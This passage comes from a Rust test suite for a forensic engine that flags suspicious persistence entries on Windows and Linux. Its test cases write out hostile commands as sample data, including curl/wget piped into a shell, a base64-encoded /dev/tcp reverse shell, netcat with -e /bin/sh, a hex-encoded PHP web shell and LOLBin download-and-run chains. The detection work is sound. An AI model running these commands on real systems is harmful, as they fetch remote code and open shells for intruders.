            ("linux:udev:run_action", "Udev [60-persistent-storage.rules line 9]: KERNEL==\"sd*\", RUN+=\"/sbin/modprobe sg\""),
            ("linux:systemd:service", "Systemd Unit: sssd-autofs.service (Desc: SSSD AutoFS Service responder, Exec: -/bin/chown root:root /var/log/sssd/sssd_autofs.log)"),
            ("linux:systemd:service", "Systemd Unit: initrd-parse-etc.service (Desc: Reload Configuration from the Real Root, Exec: -systemctl daemon-reload)"),
            ("linux:systemd:service", "Systemd Unit: initrd-udevadm-cleanup-db.service (Desc: Cleanup udevd DB, Exec: mount -o remount,rw /)"),
            ("linux:systemd:socket", "Systemd Activation [docker.socket]: ListenStream=/run/docker.sock"),
            ("linux:cron:system_job", "System Cron: test -x /usr/sbin/logrotate && zcat -f /var/log/x.gz > /dev/null (File: /etc/cron.d/x)"),
        ];
        for (technique, cmd) in quiet {
            let fired = ids(technique, cmd);
            let high: Vec<&str> = fired.iter().copied().filter(|id| by_id(id).map(|r| r.level == Level::High).unwrap_or(false)).collect();
            assert!(high.is_empty(), "{cmd}: {high:?}");
            assert!(!fired.contains(&"H3011"), "{cmd}: {fired:?}");
        }
    }

    /// A deleted task file known by its name is flagged for being gone, not for
    /// where task files are kept.
    #[test]
    fn a_file_trace_is_flagged_only_for_being_gone() {
        let e = Event {
            timestamp: "2026-11-10 08:33:31.252".into(),
            computer: "H".into(),
            artifact: "windows:persistence:deleted:scheduled_task__xml_".into(),
            target_username: "System".into(),
            subject_username: "System".into(),
            commandline: Some("\\Windows\\System32\\Tasks\\x".into()),
            source_file: "partition_0.traces\\faramir_traces.json:file deleted, change journal; created before the journal starts".into(),
            ..Default::default()
        };
        let r = normalize(0, &e);
        let hit: Vec<&str> = matching(&r).iter().map(|x| x.id).collect();
        assert_eq!(hit, vec!["H3014"], "{hit:?}");
    }

    #[test]
    fn folder_rules() {
        assert!(ids("windows:persistence:registry_run_key", "C:\\Users\\bob\\AppData\\Local\\Temp\\x.exe").contains(&"H3001"));
        assert!(ids("linux:systemd:service", "Systemd Unit: x.service (Desc: x, Exec: /dev/shm/x)").contains(&"H3001"));
        assert!(ids("windows:persistence:registry_run_key", "C:\\Users\\bob\\AppData\\Roaming\\x\\x.exe").contains(&"H3002"));
        assert!(ids("windows:persistence:registry_run_key", "C:\\Users\\bob\\Documents\\x.exe").contains(&"H3003"));
        assert!(ids("linux:cron:user_spool", "User Cron 0 * * * *: /home/u/.cache/.x/run").contains(&"H3003"));
        assert!(ids("windows:persistence:registry_run_key", "C:\\x.exe").contains(&"H3015"));
        assert!(ids("windows:persistence:registry_run_key", "C:\\ProgramData\\deadbeef01.exe").contains(&"H3013"));
        assert!(ids("windows:persistence:deleted:registry_run_key", "C:\\Windows\\system32\\x.exe").contains(&"H3014"));
        assert!(!ids("windows:persistence:browser_extension", "chrome abc [store]").contains(&"H3002"));
    }
    fn row_at(artifact: &str, cmd: &str, location: &str) -> Row {
        let e = Event { computer: "H".into(), artifact: artifact.into(), subject_username: "root".into(), target_username: "root".into(), commandline: Some(cmd.into()), source_file: location.into(), ..Default::default() };
        normalize(0, &e)
    }

    /// What Meterpreter and Cobalt Strike install to become SYSTEM, as the public
    /// case "The Stolen Szechuan Sauce" has it in a deleted key of its SYSTEM hive.
    #[test]
    fn getsystem_service() {
        let pipe = ids("windows:persistence:deleted:windows_service", r"cmd.exe /c echo pmhrio > \\.\pipe\pmhrio");
        assert!(pipe.contains(&"H1025"), "{pipe:?}");
        // a pipe of this machine is not the share of another
        assert!(!pipe.contains(&"H1013"), "{pipe:?}");
        assert!(ids("windows:persistence:windows_service", r"%COMSPEC% /c echo 559891bb017 > \\.\pipe\5e120a").contains(&"H1025"));
        assert!(ids("windows:persistence:windows_service", r"rundll32.exe C:\Users\test\AppData\Local\Temp\tmexsn.dll,a /p:tmexsn").contains(&"H1025"));
        assert_eq!(by_id("H1025").unwrap().level, Level::High);
        // a share is still a share, and what only names a pipe or only echoes is neither
        assert!(ids("windows:persistence:windows_service", r"\\srv\share\x.exe").contains(&"H1013"));
        for other in [r"cmd.exe /c echo done > C:\Windows\Temp\x.log", r"C:\Program Files\Vendor\agent.exe --pipe \\.\pipe\agent", r"rundll32.exe shell32.dll,Control_RunDLL"] {
            assert!(!ids("windows:persistence:windows_service", other).contains(&"H1025"), "{other}");
        }
    }

    /// The folder of the system is not the system: `coreupdater.exe` in System32
    /// is the service of the attacker of the same public case.
    #[test]
    fn a_name_windows_does_not_ship_in_a_system_folder() {
        for evil in [r"C:\Windows\System32\coreupdater.exe", r"C:\Windows\vmtoolsIO.exe -install", r"%SystemRoot%\SysWOW64\upd4te.dll"] {
            let i = ids("windows:persistence:windows_service", evil);
            assert!(i.contains(&"H1026"), "{evil}: {i:?}");
        }
        assert_eq!(by_id("H1026").unwrap().level, Level::Medium);
        for fine in [
            r"C:\Windows\System32\svchost.exe -k netsvcs",
            r"C:\Windows\System32\spoolsv.exe",
            r"%SystemRoot%\system32\failover.exe",
            // the drivers of a machine's hardware, under their makers' names
            r"\SystemRoot\System32\drivers\vxn68x64.sys",
            r"C:\Windows\System32\DriverStore\FileRepository\x.inf_amd64_1\vendorsvc.exe",
            // outside the folders of the system it is another rule's to say
            r"C:\Program Files\Vendor\coreupdater.exe",
            // not a program, a library or a driver
            r"C:\Windows\System32\notes.txt",
        ] {
            assert!(!ids("windows:persistence:windows_service", fine).contains(&"H1026"), "{fine}");
        }
    }

    /// The unit of the public case "Compromised HDFS Cluster": a PHP script kept
    /// running by systemd.
    #[test]
    fn a_unit_made_on_the_machine_that_runs_a_script() {
        let unit = |cmd: &str, at: &str| matching(&row_at("linux:systemd:service", &format!("Systemd Unit: x.service (Desc: d, Exec: {cmd})"), at)).iter().map(|r| r.id).collect::<Vec<_>>();
        let own = "/etc/systemd/system/cluster.service";
        for cmd in ["/usr/bin/env php /usr/local/hadoop/bin/cluster.php", "/usr/bin/python3 /opt/x/agent.py", "/bin/bash /root/start.sh", "-/usr/bin/perl /srv/x.pl", "/usr/bin/env FOO=1 python3.8 /x.py"] {
            assert!(unit(cmd, own).contains(&"H2031"), "{cmd}: {:?}", unit(cmd, own));
        }
        // a program is not a script
        assert!(!unit("/usr/sbin/sshd -D", own).contains(&"H2031"));
        assert!(!unit("/usr/local/bin/envoy --config /etc/envoy.yaml", own).contains(&"H2031"));
        // a package's unit, and the link that enables a unit, are not units made here
        assert!(!unit("/bin/sh -e /lib/x.sh", "/lib/systemd/system/x.service").contains(&"H2031"));
        assert!(!unit("/bin/sh -e /lib/x.sh", "/etc/systemd/system/sysinit.target.wants/friendly-recovery.service").contains(&"H2031"));
    }

    /// What two public Linux images (Ubuntu 14.04 and 16.04) fired on that was
    /// theirs from the day they were installed.
    #[test]
    fn what_an_old_ubuntu_ships_fires_nothing() {
        // `sh -ec` stops at the first error; PowerShell's `-ec` is an encoded command
        let ifup = matching(&row_at("linux:systemd:service", "Systemd Unit: ifup@.service (Desc: ifup for %I, Exec: /bin/sh -ec 'ifup --allow=hotplug %I; ifup --allow=auto %I; \\)", "/lib/systemd/system/ifup@.service")).iter().map(|r| r.id).collect::<Vec<_>>();
        assert!(!ifup.contains(&"H3006") && !ifup.contains(&"H3013"), "{ifup:?}");
        assert!(ids("windows:persistence:registry_run_key", "powershell -nop -ec SQBFAFgA").contains(&"H3006"));
        // a name of two letters in a folder of the system
        assert!(!ids("linux:sysv:init_script", "SysV Init Script: /sbin/ip (3 lines)").contains(&"H3013"));
        assert!(ids("linux:cron:system_job", "System Cron: /tmp/ab").contains(&"H3013"));
        assert!(!ids("linux:sysv:init_script", "SysV Init Script: /etc/init.d/rc (163 lines)").contains(&"H3013"));
        // Defender's engine in Defender's folder is where it belongs; under its name anywhere else it is not
        assert!(!ids("windows:persistence:windows_service", r#""C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26100.4-0\MsMpEng.exe""#).contains(&"H1004"));
        assert!(ids("windows:persistence:windows_service", r"C:\ProgramData\Updates\MsMpEng.exe").contains(&"H1004"));
        // `//bin/x` is `/bin/x`
        let dbus = row_at("linux:systemd:service", "Systemd Unit: dbus.service (Desc: D-Bus, Exec: //bin/dbus-daemon --system)", "/lib/systemd/system/dbus.service");
        assert_eq!(dbus.image, "/bin/dbus-daemon");
        assert!(!matching(&dbus).iter().any(|r| r.id == "H2007"));
        // the files insserv keeps beside the init scripts
        for stock in ["/etc/init.d/.depend.boot", "/etc/init.d/.legacy-bootordering"] {
            assert!(!ids("linux:sysv:init_script", &format!("SysV Init Script: {stock} (22 lines)")).contains(&"H2023"), "{stock}");
        }
        assert!(ids("linux:sysv:init_script", "SysV Init Script: /etc/init.d/.x (22 lines)").contains(&"H2023"));
        // what the journal says of a file that is gone names a file and runs nothing
        let gone = matching(&row_at("linux:previous_version:file", "/home/hadoop/.bashrc (4218 bytes) [previous version written 2017-11-08 18:13:30.000, journal seq 30943 (replaced by rename)]", "ext4 journal")).iter().map(|r| r.id).collect::<Vec<_>>();
        assert_eq!(gone, vec!["H3014"]);
    }

    /// Rules that read the folder are one piece of evidence on a row.
    #[test]
    fn the_folder_is_counted_once() {
        let fired = |ids: &[&str]| ids.iter().map(|id| by_id(id).unwrap()).collect::<Vec<_>>();
        let ten = |_: &str| 10;
        assert_eq!(points_of(&fired(&["H3002"]), ten), 10);
        assert_eq!(points_of(&fired(&["H1009", "H1015", "H3002"]), ten), 10, "a script of SYSTEM in AppData is in AppData once");
        assert_eq!(points_of(&fired(&["H3006", "H1002"]), ten), 20, "what the command does is not where it is");
        assert_eq!(points_of(&fired(&["H3006", "H3002", "H1015"]), ten), 20);
        // the heaviest of those that read the folder
        assert_eq!(points_of(&fired(&["H3001", "H3002", "H3013"]), |id| if id == "H3001" { 33 } else { 20 }), 53);
        assert_eq!(points_of(&[], ten), 0);
        for id in READS_THE_FOLDER {
            assert!(by_id(id).is_some(), "{id}");
        }
    }

    const RUN: &str = "windows:persistence:registry_run_key";
    const TASK: &str = "windows:persistence:scheduled_task";
    const CRON: &str = "linux:cron:user_spool";

    /// `\x3` begins the name of a folder or a file on Windows; it is the code of
    /// a character on Linux, and on Windows where something decodes it.
    #[test]
    fn a_folder_or_a_file_whose_name_starts_with_x3_is_not_an_escaped_character() {
        for cmd in [r"C:\Program Files\Vendor\x32\agent.exe", r"rundll32.exe C:\Windows\System32\X3DAudio1_7.dll,Start", r"D:\x360ce\x360ce.exe"] {
            assert!(!ids(RUN, cmd).contains(&"H3006"), "{cmd}: {:?}", ids(RUN, cmd));
        }
        let php = r"User Cron: echo -e '\x3c\x3fphp system($_GET[0]);' > /var/www/html/a.php";
        assert!(ids(CRON, php).contains(&"H3006"), "{:?}", ids(CRON, php));
        for decoded in [r#"C:\Windows\System32\bash.exe -c "echo -e \x3c\x3f > a""#, r#"C:\Windows\System32\bash.exe -c "x=$'\x3c\x3f'""#] {
            assert!(ids(RUN, decoded).contains(&"H3006"), "{decoded}: {:?}", ids(RUN, decoded));
        }
    }

    /// `/NC` of robocopy is a switch, and `level` is a word of many commands.
    #[test]
    fn a_switch_or_an_ordinary_word_is_not_the_tool_of_that_name() {
        let copy = ids(TASK, r"robocopy \\srv\d D:\bak /MIR /NP /NC /NS");
        assert!(!copy.contains(&"H3007"), "{copy:?}");
        for (artifact, cmd) in [
            (RUN, r"reg add HKLM\Software\Vendor\Agent /v Level /t REG_DWORD /d 3 /f"),
            (TASK, "netsh trace start level=5"),
            ("linux:boot:rc_local", "rc.local [line 4]: echo level auto > /proc/acpi/ibm/fan"),
            (CRON, "User Cron: /usr/local/bin/report --beacon --empire tor"),
        ] {
            let hit = ids(artifact, cmd);
            assert!(!hit.contains(&"H3008") && !hit.contains(&"H3007"), "{cmd}: {hit:?}");
        }
        // the tool itself: as the image, or as a word with its path or its `.exe`
        assert!(ids("windows:persistence:windows_service", r#""C:\Program Files\Level\level.exe" --service"#).contains(&"H3008"));
        assert!(ids(RUN, r"cmd /c start /b C:\ProgramData\t\tor.exe -f torrc").contains(&"H3007"));
        assert!(ids(RUN, "cmd /c start /b beacon.exe").contains(&"H3007"));
        assert!(ids(CRON, "User Cron: /usr/bin/tor -f /etc/tor/torrc").contains(&"H3007"));
        assert!(ids(CRON, "User Cron: cd /opt && ./bore local 22 --to 203.0.113.9").contains(&"H3007"));
        // a tool whose name is no ordinary word is still read as a word alone
        assert!(ids(RUN, "cmd /c start /b nc 203.0.113.9 4444").contains(&"H3007"));
        assert!(ids(CRON, "User Cron: sleep 30; chisel client 203.0.113.9:443 R:socks").contains(&"H3007"));
    }

    /// `| sha256sum` is not `| sh`, and a pipe into an interpreter with nothing
    /// brought from the network is a script reading its input.
    #[test]
    fn a_pipe_into_an_interpreter_is_a_download_only_beside_a_download() {
        for cmd in ["User Cron: find /etc -type f | sha256sum", "User Cron: ls /srv/in | shuf", "User Cron: journalctl -u app | python3 /opt/app/parse.py"] {
            assert!(!ids(CRON, cmd).contains(&"H3004"), "{cmd}: {:?}", ids(CRON, cmd));
        }
        for cmd in [
            "User Cron: curl -fsSL http://198.51.100.7/x.sh | sh",
            "User Cron: wget -q -O - http://198.51.100.7/i.sh | bash > /dev/null 2>&1",
            "User Cron: (curl -fsSL -m180 http://198.51.100.7/ex.sh||wget -q -T180 -O- http://198.51.100.7/ex.sh)|sh",
            "User Cron: curl -s 203.0.113.9/a.sh | /bin/bash",
        ] {
            assert!(ids(CRON, cmd).contains(&"H3004"), "{cmd}: {:?}", ids(CRON, cmd));
        }
        // decoded and run with nothing downloaded: the encoding is what is said
        let decoded = ids(CRON, "User Cron: echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTguNTEuMTAwLjcvNDQ0NCAwPiYx | base64 -d | bash");
        assert!(decoded.contains(&"H3006") && !decoded.contains(&"H3004"), "{decoded:?}");
    }

    /// `-O -` writes what was fetched to the standard output: a job that sends
    /// that to `/dev/null` asked a page and kept nothing.
    #[test]
    fn what_is_written_to_the_standard_output_is_not_kept() {
        for ping in [
            "User Cron: wget -q -O - https://site.example/wp-cron.php?doing_wp_cron >/dev/null 2>&1",
            "User Cron: wget -q -O- https://site.example/wp-cron.php?doing_wp_cron >/dev/null 2>&1",
            "User Cron: curl -s -o - https://site.example/wp-cron.php?doing_wp_cron >/dev/null 2>&1",
        ] {
            let hit = ids(CRON, ping);
            assert!(!hit.contains(&"H3004") && !hit.contains(&"H3016"), "{ping}: {hit:?}");
        }
        // sent to a file, or written to one, it is kept
        for kept in ["User Cron: wget -q -O - https://x.example/a > /var/lib/a", "User Cron: wget -q -O /var/lib/a https://x.example/a", "User Cron: curl -s https://x.example/a -o /var/lib/a"] {
            assert!(ids(CRON, kept).contains(&"H3004"), "{kept}: {:?}", ids(CRON, kept));
        }
    }

    /// `wextract_cleanup0` in RunOnce: an installer removing its temporary folder.
    #[test]
    fn an_installer_removing_its_own_folder_is_not_a_script_host() {
        let cleanup = r#"rundll32.exe C:\Windows\system32\advpack.dll,DelNodeRunDLL32 "C:\Users\x\AppData\Local\Temp\IXP000.TMP\""#;
        assert!(!ids(RUN, cleanup).contains(&"H1003"), "{:?}", ids(RUN, cleanup));
        for runs in [
            r"rundll32.exe advpack.dll,LaunchINFSection C:\Users\Public\a.inf,DefaultInstall_SingleUser,1,",
            r"rundll32.exe ieadvpack.dll,LaunchINFSection C:\ProgramData\a.inf,,1,",
            r"rundll32.exe C:\Windows\System32\advpack.dll,RegisterOCX C:\ProgramData\a.dll",
        ] {
            assert!(ids(RUN, runs).contains(&"H1003"), "{runs}: {:?}", ids(RUN, runs));
        }
    }

    /// A share is `\\host\…` where a word starts.
    #[test]
    fn a_doubled_separator_and_a_path_of_this_machine_are_not_a_share() {
        for cmd in [r#"wscript.exe "C:\Scripts\\logon.vbs""#, r#"rundll32 "\\?\C:\Program Files\Vendor\x.dll",Entry"#, r"rundll32 \\.\C:\Windows\System32\shell32.dll,Control_RunDLL"] {
            assert!(!ids(RUN, cmd).contains(&"H1001"), "{cmd}: {:?}", ids(RUN, cmd));
        }
        for cmd in [r"rundll32 \\203.0.113.9\s\a.dll,Run", r"regsvr32 /s /n /u /i:\\203.0.113.9\s\a.sct scrobj.dll", r#"mshta "\\fs01\share\a.hta""#] {
            assert!(ids(RUN, cmd).contains(&"H1001"), "{cmd}: {:?}", ids(RUN, cmd));
        }
    }

    /// The libraries of .NET are named with dots.
    #[test]
    fn a_library_named_with_dots_has_no_double_extension() {
        for name in ["Ionic.Zip.dll", "Aspose.Pdf.dll", "System.Xml.dll"] {
            let cmd = format!(r"C:\Program Files\Vendor\{name}");
            assert!(!ids("windows:persistence:com_object_hijacking", &cmd).contains(&"H1010"), "{name}: {:?}", ids("windows:persistence:com_object_hijacking", &cmd));
        }
        for name in ["invoice.pdf.exe", "photo.jpg.scr", "notes.txt.lnk"] {
            let cmd = format!(r"C:\Users\bob\Downloads\{name}");
            assert!(ids(RUN, &cmd).contains(&"H1010"), "{name}: {:?}", ids(RUN, &cmd));
        }
    }

    /// In `nc -z db 5432 && su -c …` the `-c` is of `su`.
    #[test]
    fn what_netcat_is_told_ends_where_its_command_ends() {
        for cmd in ["User Cron: nc -z db 5432 && su -c '/opt/app/run' app", "User Cron: nc -z db 5432; ls -l -p /srv", "User Cron: nc -z db 5432 | logger -e -c"] {
            assert!(!ids(CRON, cmd).contains(&"H3005"), "{cmd}: {:?}", ids(CRON, cmd));
        }
        for cmd in ["User Cron: sleep 5 && nc 10.0.0.5 4444 -e /bin/sh", "User Cron: /bin/busybox nc 198.51.100.7 4444 -e /bin/sh", "User Cron: true; nc -l -p 4444 &"] {
            assert!(ids(CRON, cmd).contains(&"H3005"), "{cmd}: {:?}", ids(CRON, cmd));
        }
    }

    /// After `cmd /c`, what `del`, `net` or `echo` are given is data: nothing
    /// runs from the folder, the share or the log they name.
    #[test]
    fn what_a_command_of_cmd_is_given_is_not_what_runs() {
        const SERVICE: &str = "windows:persistence:windows_service";
        let del = row(TASK, r"cmd /c del /q C:\Windows\Temp\*.tmp");
        assert!(del.image.ends_with("cmd") && del.launcher == "cmd", "{} {}", del.image, del.launcher);
        let hit = ids(TASK, r"cmd /c del /q C:\Windows\Temp\*.tmp");
        assert!(!hit.contains(&"H3001") && !hit.contains(&"H1014"), "{hit:?}");
        let hit = ids(TASK, r"cmd /c net use Z: \\srv\share");
        assert!(!hit.contains(&"H1013"), "{hit:?}");
        let hit = ids(TASK, r"cmd /c echo %date% >> C:\logs\boot.log");
        assert!(!hit.contains(&"H1014"), "{hit:?}");
        let hit = ids(TASK, r#"C:\Windows\System32\cmd.exe /c "del /q C:\Windows\Temp\*.tmp""#);
        assert!(!hit.contains(&"H3001") && !hit.contains(&"H1014"), "{hit:?}");
        // what runs after it is still what runs
        assert!(ids(SERVICE, r"cmd /c copy \\srv\s\a.exe C:\Users\Public\a.exe & C:\Users\Public\a.exe").contains(&"H3001"));
        assert!(ids(SERVICE, r"cmd /c cd /d C:\Windows\Temp && C:\Windows\Temp\s.bat").contains(&"H3001"));
        assert!(ids(SERVICE, r"%COMSPEC% /c C:\Users\Public\run.bat").contains(&"H3001"));
        assert!(ids(SERVICE, r#"cmd /c "bitsadmin /transfer j /download /priority high http://198.51.100.7/a.exe %TEMP%\a.exe & %TEMP%\a.exe""#).contains(&"H3004"));
        // the script `ftp -s:` is given is what ftp runs
        let ftp = ids(SERVICE, r#"cmd /c "echo open 198.51.100.7>C:\ProgramData\f.txt&echo get a.exe>>C:\ProgramData\f.txt&ftp -s:C:\ProgramData\f.txt""#);
        assert!(ftp.contains(&"H1014"), "{ftp:?}");
    }

    /// `C:\PROGRA~2` is `C:\Program Files (x86)`.
    #[test]
    fn a_short_name_of_program_files_is_program_files() {
        const BHO: &str = "windows:persistence:shell_extension___bho";
        let groove = row(BHO, r"{99FD978C-D287-4F50-827F-B2C658EDA8E7} -> C:\PROGRA~2\MICROS~1\Office14\GROOVEEX.DLL");
        assert_eq!(groove.family, DirFamily::ProgramFiles, "{}", groove.image);
        assert!(!matching(&groove).iter().any(|r| r.id == "H1008"));
        assert_eq!(row(RUN, r"C:\PROGRA~1\Vendor\agent.exe").family, DirFamily::ProgramFiles);
        assert_eq!(row(RUN, r"C:\PROGRA~3\Vendor\agent.exe").family, DirFamily::ProgramData);
        // a folder of that name anywhere else is a folder of that name
        assert!(ids(BHO, r"C:\Users\bob\PROGRA~2\x.dll").contains(&"H1008"));
    }

    /// The signed binaries that run a file somebody else wrote are launchers:
    /// the file is the image, and its folder is read.
    #[test]
    fn a_proxy_binary_is_a_launcher_with_or_without_its_extension() {
        let odbc = row(RUN, r"odbcconf.exe /a {REGSVR C:\ProgramData\x.dll}");
        assert_eq!((odbc.launcher.as_str(), odbc.image.as_str()), ("odbcconf.exe", r"c:\programdata\x.dll"));
        assert!(matching(&odbc).iter().any(|r| r.id == "H1020"), "{:?}", ids(RUN, r"odbcconf.exe /a {REGSVR C:\ProgramData\x.dll}"));
        for (cmd, image) in [
            (r"cmstp.exe /ni /s C:\Users\bob\AppData\Roaming\c.inf", r"c:\users\bob\appdata\roaming\c.inf"),
            (r"pcalua -a C:\Users\bob\AppData\Roaming\p.exe", r"c:\users\bob\appdata\roaming\p.exe"),
            (r"msxsl.exe C:\Users\bob\AppData\Roaming\a.xml C:\Users\bob\AppData\Roaming\b.xsl", r"c:\users\bob\appdata\roaming\a.xml"),
            (r"installutil /logfile= /U C:\Users\bob\AppData\Roaming\a.dll", r"c:\users\bob\appdata\roaming\a.dll"),
            (r"regasm /U C:\Users\bob\AppData\Roaming\a.dll", r"c:\users\bob\appdata\roaming\a.dll"),
            (r"regsvcs C:\Users\bob\AppData\Roaming\a.dll", r"c:\users\bob\appdata\roaming\a.dll"),
            (r"msbuild C:\Users\bob\AppData\Roaming\build.xml", r"c:\users\bob\appdata\roaming\build.xml"),
            (r#"forfiles /p c:\windows\system32 /m notepad.exe /c "C:\Users\bob\AppData\Roaming\run.exe""#, r"c:\users\bob\appdata\roaming\run.exe"),
        ] {
            let r = row(RUN, cmd);
            assert_eq!(r.image, image, "{cmd}");
            assert!(matching(&r).iter().any(|rule| rule.id == "H1020"), "{cmd}: {:?}", ids(RUN, cmd));
        }
        // from a scratch folder the folder itself is the high rule
        assert!(ids(RUN, r"pcalua.exe -a C:\Users\Public\Documents\payload.exe").contains(&"H3001"));
    }

    /// The tags and slots the review found wrong.
    #[test]
    fn udev_has_its_own_technique_and_appinit_of_the_32_bit_view_is_a_rare_slot() {
        assert_eq!(by_id("H2021").unwrap().attack, "T1546.017");
        assert!(ids("windows:persistence:appinit_dlls__wow6432node_", r"C:\Windows\SysWOW64\hook.dll").contains(&"H1012"));
        assert!(ids("windows:persistence:appinit_dlls", r"C:\Windows\System32\hook.dll").contains(&"H1012"));
        for shell in ["cmd.exe", r"C:\Users\Public\sh.exe"] {
            assert!(!ids("windows:persistence:safeboot_alternateshell", shell).contains(&"H1012"), "{shell}");
        }
    }

    /// A module of IIS is judged by its name where its folder says nothing, and
    /// a managed one by the namespace of its type.
    #[test]
    fn an_iis_module_that_iis_does_not_install_is_said_even_in_a_system_folder() {
        const IIS: &str = "windows:persistence:iis_module";
        for planted in [r"%windir%\System32\inetsrv\cache64.dll", r"C:\Windows\System32\inetsrv\HttpCacheModule.dll", r"C:\Program Files\IIS\Vendor\filter64.dll", "cache64.dll"] {
            let hit = ids(IIS, planted);
            assert!(hit.contains(&"H1028") && !hit.contains(&"H1008") && !hit.contains(&"H1029"), "{planted}: {hit:?}");
        }
        for stock in [r"%windir%\System32\inetsrv\cachuri.dll", r"%windir%\System32\inetsrv\iisetw.dll", r"%windir%\Microsoft.NET\Framework64\v4.0.30319\webengine4.dll"] {
            let hit = ids(IIS, stock);
            assert!(!hit.contains(&"H1028") && !hit.contains(&"H1029"), "{stock}: {hit:?}");
        }
        // outside the system folders the folder is what speaks, once
        let outside = ids(IIS, r"C:\ProgramData\iis\cache64.dll");
        assert!(outside.contains(&"H1008") && !outside.contains(&"H1028"), "{outside:?}");
        for own in ["Contoso.Web.Hooks.RequestTap, Contoso.Web.Hooks", "RequestTap", "SystemWeb.Tap, SystemWeb", "Microsoftish.Tap"] {
            let hit = ids(IIS, own);
            assert!(hit.contains(&"H1029") && !hit.contains(&"H1028"), "{own}: {hit:?}");
        }
        for framework in [
            "System.Web.Security.FormsAuthenticationModule",
            "System.ServiceModel.Activation.HttpModule, System.ServiceModel.Activation, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35",
            "Microsoft.AspNet.SessionState.SessionStateModuleAsync, Microsoft.AspNet.SessionState.SessionStateModule",
        ] {
            let hit = ids(IIS, framework);
            assert!(!hit.contains(&"H1029") && !hit.contains(&"H1028"), "{framework}: {hit:?}");
        }
        for id in ["H1028", "H1029"] {
            let rule = by_id(id).unwrap();
            assert_eq!((rule.level, rule.attack), (Level::Medium, "T1505.004"), "{id}");
        }
        // only rows of IIS
        let service = ids("windows:persistence:windows_service", r"C:\Windows\System32\inetsrv\cache64.dll");
        assert!(!service.contains(&"H1028") && !service.contains(&"H1029"), "{service:?}");
    }

    /// A handler of IIS is judged by what it runs, and by the requests it is given.
    #[test]
    fn an_iis_handler_is_judged_by_what_it_runs_and_by_what_it_answers() {
        const IIS: &str = "windows:persistence:iis_handler";
        // (the row of a handler: the requests it answers, an arrow, what runs for them)
        let said = |cmd: &str, place: &str| -> String {
            let path = place.split_once("[path ").map(|x| x.1).and_then(|rest| rest.split([',', ']']).next()).unwrap_or("").trim();
            format!("{path} -> {cmd}")
        };
        let at = |cmd: &str, place: &str| -> Vec<&'static str> { ids(IIS, &said(cmd, place)) };
        // what ASP.NET registers, on the paths it registers it for: nothing
        for (cmd, place) in [
            ("System.Web.UI.PageHandlerFactory", r"handlers\PageHandlerFactory-Integrated-4.0 [path *.aspx, verb GET,HEAD,POST,DEBUG]"),
            ("System.Web.Handlers.TraceHandler", r"handlers\TraceHandler-Integrated [path trace.axd, verb GET,HEAD,POST,DEBUG]"),
            ("System.ServiceModel.Activation.HttpHandler, System.ServiceModel.Activation, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35", r"handlers\svc-Integrated-4.0 [path *.svc, verb *]"),
            (r"%windir%\Microsoft.NET\Framework64\v4.0.30319\aspnet_isapi.dll", r"handlers\PageHandlerFactory-ISAPI-4.0_64bit [path *.aspx, verb GET,HEAD,POST,DEBUG]"),
            ("System.Web.StaticFileHandler", r"handlers\png [path *.png, verb *]"),
            (r"%windir%\system32\inetsrv\asp.dll", r"handlers\ASPClassic [path *.asp, verb GET,HEAD,POST]"),
            (r"%windir%\system32\inetsrv\asp.dll", r"handlers\SecurityCertificate [path *.cer, verb GET,HEAD,POST]"),
        ] {
            let hit = at(cmd, place);
            assert!(!hit.iter().any(|id| ["H1030", "H1031", "H1033", "H1008"].contains(id)), "{cmd} at {place}: {hit:?}");
            assert!(super::super::known_good::stock_reason(&row(IIS, &said(cmd, place))).is_some(), "{cmd}");
        }
        // the web enrolment of the certificate services gives its certificate files to classic ASP: only there
        for path in ["*.crl", "*.p7b"] {
            let asp = "C:" .to_string() + &["", "Windows", "system32", "inetsrv", "asp.dll"].join(&'\\'.to_string());
            let ids_at = |place: &str| -> Vec<&'static str> { matching(&row_at(IIS, &format!("{path} -> {asp}"), &format!("C:/inetpub/history/CFGHISTORY_0000000003/applicationHost.config:handlers/x [path {path}, verb GET,HEAD,POST, location {place}]"))).iter().map(|r| r.id).collect() };
            let there = ids_at("Default Web Site/CertSrv");
            assert!(!there.iter().any(|id| ["H1030", "H1031", "H1033"].contains(id)), "{path}: {there:?}");
            let elsewhere = ids_at("Default Web Site/app");
            assert!(elsewhere.contains(&"H1033"), "{path}: {elsewhere:?}");
        }
        // somebody's own type, or a program that is not the library of ASP.NET
        for cmd in ["Contoso.Web.Tap, Contoso.Web", "Tap", r"C:\PHP\php-cgi.exe -c C:\PHP\php.ini", r"C:\ProgramData\iis\x.dll", r"C:\inetpub\temp\aspnet_isapi.dll", r"C:\inetpub\wwwroot\bin\asp.dll"] {
            let hit = at(cmd, r"handlers\x [path *.axd, verb *]");
            assert!(hit.contains(&"H1030") && !hit.contains(&"H1031"), "{cmd}: {hit:?}");
        }
        // a file a server only sends, given to the engine that runs pages
        for (cmd, place) in [
            ("System.Web.UI.PageHandlerFactory", r"handlers\img [path *.png, verb *]"),
            ("System.Web.UI.SimpleHandlerFactory", r"handlers\css [path *.css, verb GET, location Default Web Site/app]"),
            (r"%windir%\Microsoft.NET\Framework64\v4.0.30319\aspnet_isapi.dll", r"handlers\txt [path notes.txt, verb *]"),
            (r"%windir%\system32\inetsrv\asp.dll", r"handlers\gif [path *.gif, verb *]"),
        ] {
            let hit = at(cmd, place);
            assert!(hit.contains(&"H1031") && !hit.contains(&"H1030"), "{cmd} at {place}: {hit:?}");
        }
        // any other file type that is not a page's: said, and not habitual
        for (cmd, place) in [
            ("System.Web.UI.PageHandlerFactory", r"handlers\html [path *.html, verb *]"),
            ("System.Web.UI.PageHandlerFactory", r"handlers\all [path *, verb *]"),
            (r"%windir%\system32\inetsrv\asp.dll", r"handlers\bak [path *.bak, verb GET]"),
        ] {
            let hit = at(cmd, place);
            assert!(hit.contains(&"H1033") && !hit.contains(&"H1031") && !hit.contains(&"H1030"), "{cmd} at {place}: {hit:?}");
            assert!(super::super::known_good::stock_reason(&row(IIS, &said(cmd, place))).is_none(), "{cmd} at {place}");
        }
        assert_eq!((by_id("H1033").unwrap().level, by_id("H1033").unwrap().attack), (Level::Medium, "T1505.003"));
        assert_eq!((by_id("H1030").unwrap().level, by_id("H1030").unwrap().attack), (Level::Medium, "T1505.004"));
        assert_eq!((by_id("H1031").unwrap().level, by_id("H1031").unwrap().attack), (Level::High, "T1505.003"));
        // only rows of handlers
